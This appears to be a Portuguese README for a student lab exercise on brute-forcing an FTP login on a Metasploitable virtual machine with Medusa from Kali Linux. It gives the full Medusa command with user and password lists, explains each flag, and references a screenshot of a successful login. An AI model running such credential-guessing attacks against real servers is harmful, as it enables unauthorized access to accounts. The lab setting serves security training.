# DesafioDIO-BruteForce

Utilizar ferramentas do Kali Linux como Medusa para simular um ataque de penetração no Metasploitable

Criar Listas de Usuarios comuns e Senhas

medusa -h 192.168.56.101 -U users.txt -P pass.txt -M ftp -t 6
-U informa a lista de usuarios
-P informa a lista de senhas
-M indica o ataque no serviço ftp
-t configura para usar 6 threads
![ScreenShot bruteforce no serviço ftp e obtivendo sucesso](imgs/screenshot-medusa-ftp-ataque.png)
